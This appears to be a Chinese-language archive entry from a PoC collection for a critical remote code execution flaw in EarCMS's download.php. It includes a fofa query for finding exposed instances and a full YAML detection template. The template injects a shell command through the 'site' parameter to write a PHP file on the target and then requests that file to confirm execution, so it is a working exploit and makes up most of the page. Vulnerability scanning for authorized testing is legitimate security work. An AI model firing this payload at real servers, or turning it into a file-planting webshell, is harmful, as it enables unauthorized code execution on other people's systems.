---
title: 'earcms-download-php-exec: EarCMS Download PHP executable'
cve: ''
severity: 高危
type: ''
vendor: ''
product: earcms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/earcms-download-php-exec.yaml
biupoc_url: https://poc.biu.life/ti/jA6wae7Yxsuzf1NfuLt1ljaI4IndDXUliTQOjxJFA5wuzlFG5RWeucksBWfgGBZrkgVB90Nm6yPHFs6T7hCGFrjtqdD23Az-
references:
- https://github.com/emadshanab/goby-poc6/blob/master/EarCMS-download.php-Exec.json
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/EarCMS-download.php-Exec.json
- https://jiwo.org/ken/detail.php?id=3375
- https://mygit.osfipin.com/release/79867534
---

# earcms-download-php-exec: EarCMS Download PHP executable

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jA6wae7Yxsuzf1NfuLt1ljaI4IndDXUliTQOjxJFA5wuzlFG5RWeucksBWfgGBZrkgVB90Nm6yPHFs6T7hCGFrjtqdD23Az-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：earcms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="EearCMS"

## PoC

```yaml
id: earcms-download-php-exec

info:
  name: EarCMS Download PHP executable
  author: xpoc
  severity: critical
  verified: false
  description: |
    fofa: app="EearCMS"
  reference:
    - https://zhuanlan.zhihu.com/p/81934322
  tags: earcms,rce
  created: 2023/06/22

set:
  r1: randomInt(40000, 44800)
  randname: randomLowercase(6)
rules:
  r0:
    request:
      method: GET
      path: /source/pack/127.0.0.1/download.php?site=1%3Becho+%27%3C%3Fphp+echo+md5%28{{r1}}%29%3Bunlink%28__FILE__%29%3B%3F%3E%27+%3E+{{randname}}.php%3B
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /source/pack/127.0.0.1/{{randname}}.php
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(r1))))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_earcms-download-php-exec-earcms-download-php-executable.yaml`](../../pocs/2025/2025_earcms-download-php-exec-earcms-download-php-executable.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/earcms-download-php-exec.yaml
- https://github.com/emadshanab/goby-poc6/blob/master/EarCMS-download.php-Exec.json
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/EarCMS-download.php-Exec.json
- https://jiwo.org/ken/detail.php?id=3375
- https://mygit.osfipin.com/release/79867534
